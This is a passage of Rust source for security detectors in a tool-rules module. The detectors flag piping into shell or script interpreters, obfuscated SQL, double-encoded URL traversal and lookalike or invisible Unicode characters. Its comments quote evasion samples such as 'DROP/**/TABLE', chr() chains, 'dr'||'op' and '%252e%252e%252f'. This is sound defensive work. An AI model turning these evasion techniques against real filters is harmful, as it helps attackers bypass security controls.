/// `… | (bash)`, `… | { bash; }`, ``… | `bash` `` and `… | "bash"` would each
/// name no interpreter at all.
///
/// What it costs is nothing this question needs: an inline-program flag is read
/// as a flag rather than by its quoted program, and a quoted path with a space
/// in it becomes two operands — either way the verdict is the same. What is
/// deliberately kept is `=`, so an attached option value stays attached.
/// Blanking a brace costs `${IFS}` nothing either, because `shell_argv` does
/// not expand it in any case — that is `normalize_shell`'s pass, on a
/// different path.
fn statement_is_code_sink(statement: &str) -> bool {
    let ungrouped = statement.replace(['(', ')', '{', '}', '`', '\'', '"'], " ");
    crate::config::tool_rules_normalize::shell_argv(&ungrouped)
        .iter()
        .any(|argv| argv_head_is_code_sink(argv))
}

/// The flags that hand a conditional interpreter its program on the command
/// line instead of on stdin. Keyed by interpreter because the same letter
/// means different things: `-p` is node's `--print` (a program) and perl's
/// line-loop wrapper (not one).
fn inline_program_flags(base: &str) -> &'static [&'static str] {
    match base {
        "python" | "python3" => &["-c"],
        "perl" => &["-e", "-E"],
        "ruby" => &["-e"],
        "node" => &["-e", "--eval", "-p", "--print"],
        "php" => &["-r"],
        _ => &[],
    }
}

/// Flags that consume the NEXT token as their own argument. Listed so that
/// argument is not mistaken for the script operand: `python -W ignore` still
/// reads its program from stdin.
///
/// Anything absent is treated as taking no argument, which is the direction
/// that keeps a real script path visible — an unlisted argument-taking option
/// can therefore hide a sink. The list is what has been checked against each
/// interpreter's own options, not a claim to cover all of them.
fn argument_taking_flags(base: &str) -> &'static [&'static str] {
    match base {
        "python" | "python3" => &["-W", "-X"],
        "perl" => &["-I", "-M", "-m", "-F"],
        "ruby" => &["-I", "-r", "-E", "-K", "-C"],
        "node" => &["-r", "--require"],
        "php" => &["-d", "-c"],
        _ => &[],
    }
}

/// Whether a short-flag cluster ends in an inline-program letter — `perl -ne`,
/// `python -uc`.
///
/// Only the LAST letter is read, because that is the short-flag grammar: an
/// inline-program flag consumes the rest of the command line, so it can only
/// ever be the final letter of a cluster. Scanning the whole cluster instead
/// would read python's `-c` out of `-Wonce`, and a long option is a name rather
/// than a cluster at all — `--experimental-vm-modules` would otherwise carry
/// node's `-e`. A token that is not purely alphabetic after its dash is an
/// option with its value attached (`-Wignore::DeprecationWarning`), not a
/// cluster; it names no program either way, so the caller's end-of-options rule
/// still reaches the right answer.
fn cluster_carries_inline_program(base: &str, token: &str) -> bool {
    if token.starts_with("--") {
        return false;
    }
    let Some(cluster) = token.strip_prefix('-') else {
        return false;
    };
    if !cluster.chars().all(|c| c.is_ascii_alphabetic()) {
        return false;
    }
    let Some(last) = cluster.chars().next_back() else {
        return false;
    };
    inline_program_flags(base).contains(&format!("-{last}").as_str())
}

/// Whether one candidate command reads its stdin as code.
///
/// A shell always does. A conditional interpreter does whenever its argument
/// list names no program of its own: an explicit `-`, an inline-program flag,
/// or nothing but options all leave stdin as the program, while an operand
/// takes its place — whether it is a script path or a module name, since
/// `-m`'s argument is an operand like any other. `python -m json.tool` is a
/// formatter on the end of a pipe; `python -u` is an execution step, and
/// `python -u script.py` is a formatter again.
fn argv_head_is_code_sink(argv: &[&str]) -> bool {
    let Some(head) = argv.first() else {
        return false;
    };
    let base = head.rsplit('/').next().unwrap_or(head);
    if SHELL_INTERPRETERS
        .iter()
        .any(|s| base.eq_ignore_ascii_case(s))
    {
        return true;
    }
    // Carry the canonical lowercase spelling forward: the per-interpreter flag
    // tables are keyed by it, so `PYTHON3` and `python3` read the same options.
    let Some(&base) = CONDITIONAL_INTERPRETERS
        .iter()
        .find(|s| base.eq_ignore_ascii_case(s))
    else {
        return false;
    };

    let mut token_is_an_options_argument = false;
    for token in &argv[1..] {
        if token_is_an_options_argument {
            token_is_an_options_argument = false;
            continue;
        }
        // A redirection ends the command's own arguments — what follows it is a
        // file, not a program. The shell lets it glue onto whatever precedes
        // it, so the answer comes from that part rather than from the token as
        // a whole: `python a.py>out` still names its program exactly as
        // `python a.py > out` does, while `python -u>out`, a bare `>out` and a
        // file descriptor (`2>/dev/null`) all end the list without one. An
        // empty part is all-digits vacuously, which is the case `>out` needs.
        if let Some((before_redirect, _)) = token.split_once(['<', '>']) {
            if before_redirect.starts_with('-')
                || before_redirect.chars().all(|c| c.is_ascii_digit())
            {
                break;
            }
            return false;
        }
        if *token == "-"
            || inline_program_flags(base).contains(token)
            || cluster_carries_inline_program(base, token)
        {
            return true;
        }
        if !token.starts_with('-') {
            return false;
        }
        token_is_an_options_argument = argument_taking_flags(base).contains(token);
    }
    true
}

// ─── is_obfuscated_sql ────────────────────────────────────────────────────

/// A statement that assembles its own keywords instead of spelling them.
///
/// Comment-splitting (`DROP/**/TABLE`) is defeated upstream by the `sql`
/// normaliser; what it cannot collapse is a statement that *computes* the
/// keyword — `chr(68)||chr(82)…`, a hex literal that spells one, a base64 or
/// hex decode, or short quoted fragments glued together. Each of those leaves
/// the keyword absent from the text, so a rule matching the keyword is blind
/// to it while the database still executes it.
///
/// Also matches dynamic execution (`sp_executesql`, `execute immediate`),
/// which is what runs the assembled string.
///
/// The thresholds are what keep ordinary SQL out: ONE `chr()` is routine
/// (a newline, a delimiter), a chain of them is not; a hex literal counts
/// only when its bytes spell printable ASCII text.
pub fn is_obfuscated_sql(value: &str) -> bool {
    let v = canonical(value);

    // Executing a string the statement built.
    if v.contains("sp_executesql") || v.contains("execute immediate") || v.contains("dbms_sql") {
        return true;
    }

    // Turning data back into SQL text.
    if v.contains("unhex(")
        || v.contains("from_base64(")
        || v.contains("convert(varbinary")
        || v.contains("cast(0x")
    {
        return true;
    }

    // Character-by-character reconstruction.
    if v.matches("chr(").count() >= 2 || v.matches("char(").count() >= 2 {
        return true;
    }

    has_ascii_hex_literal(&v) || concatenated_fragment_count(&v) >= 2
}

/// A `0x…` literal whose bytes are all printable ASCII and include a letter —
/// i.e. one that spells a word rather than carrying binary data.
fn has_ascii_hex_literal(v: &str) -> bool {
    for (idx, _) in v.match_indices("0x") {
        if !starts_at_word_boundary(v, idx) {
            continue;
        }
        let digits: Vec<char> = v[idx + 2..]
            .chars()
            .take_while(|c| c.is_ascii_hexdigit())
            .collect();
        if digits.len() < 8 || !digits.len().is_multiple_of(2) {
            continue;
        }
        let mut printable = true;
        let mut has_letter = false;
        for pair in digits.as_chunks::<2>().0 {
            // Every char is a hex digit, so `decode_hex_pair` cannot fail —
            // but read it through the same helper rather than a second
            // hand-rolled conversion.
            let Some(byte) = decode_hex_pair(&pair.iter().collect::<String>()) else {
                printable = false;
                break;
            };
            if !(0x20..=0x7e).contains(&byte) {
                printable = false;
                break;
            }
            has_letter |= byte.is_ascii_alphabetic();
        }
        if printable && has_letter {
            return true;
        }
    }
    false
}

/// How many short quoted literals are glued to the next term by a
/// concatenation operator — the `'dr'||'op'` shape. Short is what matters:
/// concatenating whole values is ordinary SQL, splitting a word into
/// two-character pieces is not.
fn concatenated_fragment_count(v: &str) -> usize {
    let quotes: Vec<usize> = v.match_indices('\'').map(|(i, _)| i).collect();
    let mut count = 0;
    for pair in quotes.as_chunks::<2>().0 {
        let [open, close] = *pair;
        if !(1..=4).contains(&(close - open - 1)) {
            continue;
        }
        let rest = v[close + 1..].trim_start();
        if rest.starts_with("||") || rest.starts_with('+') {
            count += 1;
        }
    }
    count
}

// ─── is_double_encoded_url ────────────────────────────────────────────────

/// Characters whose encoding is the point of a traversal or injection
/// payload — a separator, a quote, or a delimiter the target parses.
const STRUCTURAL_BYTES: &[u8] = b"/\\:;'\"<>&?=%#$(){}[]|`~^, ";

/// A URL carrying a percent-escape of a percent-escape — `%252e%252e%252f`
/// for `../`, `%2527` for a quote.
///
/// The evasion works against a filter that decodes once (or not at all) and
/// a target that decodes twice: the filter sees `%252e`, the target sees `.`.
///
/// **Point this at the raw value, not a `url`-normalised one.** That
/// normaliser decodes exactly one layer by design, which is what *defeats*
/// this evasion — but it also removes the `%25` that identifies it, so on a
/// normalised field there is nothing left to detect and the detector is
/// silent rather than wrong.
///
/// One marker fires only when the twice-decoded character is structural;
/// otherwise three are needed, because spelling a word out of double-encoded
/// letters takes many and a lone `%25` before hex digits is ordinary text
/// (`100%25ABC` is "100% ABC" encoded once).
pub fn is_double_encoded_url(value: &str) -> bool {
    let v = canonical(value);
    let mut markers = 0usize;
    for (idx, _) in v.match_indices("%25") {
        let Some(byte) = decode_hex_pair(&v[idx + 3..]) else {
            continue;
        };
        markers += 1;
        if byte < 0x20 || byte == 0x7f || STRUCTURAL_BYTES.contains(&byte) {
            return true;
        }
    }
    markers >= 3
}

/// The byte the first two characters of `s` spell in hex, or `None` when
/// they are not both hex digits.
fn decode_hex_pair(s: &str) -> Option<u8> {
    let mut chars = s.chars();
    let hi = chars.next()?.to_digit(16)?;
    let lo = chars.next()?.to_digit(16)?;
    u8::try_from(hi * 16 + lo).ok()
}

// ─── is_confusable_text ───────────────────────────────────────────────────

/// Characters that render as nothing — zero-width joiners, bidi overrides,
/// the soft hyphen, the byte-order mark. Text has no reason to carry them,
/// and a keyword split by one is invisible to both a reader and a matcher.
const INVISIBLE_CHARS: &[char] = &[
    '\u{00ad}', '\u{180e}', '\u{200b}', '\u{200c}', '\u{200d}', '\u{200e}', '\u{200f}', '\u{202a}',
    '\u{202b}', '\u{202c}', '\u{202d}', '\u{202e}', '\u{2060}', '\u{2061}', '\u{2062}', '\u{2063}',
    '\u{2064}', '\u{feff}',
];

/// Non-Latin letters that render as an ASCII letter. Cyrillic and Greek only,
/// plus the fullwidth forms handled by range below — accented Latin
/// (`é`, `ï`) is deliberately absent, because it is how ordinary words in
/// ordinary languages are spelled.
const ASCII_CONFUSABLES: &[char] = &[
    // Cyrillic
    'а', 'в', 'г', 'е', 'ё', 'з', 'и', 'к', 'м', 'н', 'о', 'р', 'с', 'т', 'у', 'х', 'ѕ', 'і', 'ј',
    'һ', 'ԁ', 'ԛ', 'ԝ', 'ѵ',
    // Greek
    'α', 'β', 'ε', 'ι', 'κ', 'ν', 'ο', 'ρ', 'τ', 'υ', 'χ', 'ϲ',
];

fn is_ascii_confusable(c: char) -> bool {
    ASCII_CONFUSABLES.contains(&c) || matches!(c, 'ａ'..='ｚ' | '０'..='９')
}

/// Text that hides a keyword behind characters which only look like the ones
/// written — a Cyrillic `е` inside `sеlect`, or a zero-width joiner splitting
/// `drop` in half.
///
/// Any invisible character fires on its own. A lookalike fires only when it
/// shares a word with an ASCII letter or digit: that mixture is what makes it
/// a disguise. A word written entirely in another script is ordinary text in
/// that language and is never matched — which is also the detector's limit,
/// since a keyword spelled *wholly* in lookalikes reads as such a word.
pub fn is_confusable_text(value: &str) -> bool {
    let v = canonical(value);
    if v.chars().any(|c| INVISIBLE_CHARS.contains(&c)) {
        return true;
    }
    let mut ascii_in_word = false;
    let mut confusable_in_word = false;
    for c in v.chars() {
        if !c.is_alphanumeric() {
            ascii_in_word = false;
            confusable_in_word = false;
            continue;
        }
        if c.is_ascii_alphanumeric() {
            ascii_in_word = true;
        } else if is_ascii_confusable(c) {
            confusable_in_word = true;
        }
        if ascii_in_word && confusable_in_word {
            return true;
        }
    }
    false
}

#[cfg(test)]
#[path = "tool_rules_detectors_tests.rs"]
mod tests;
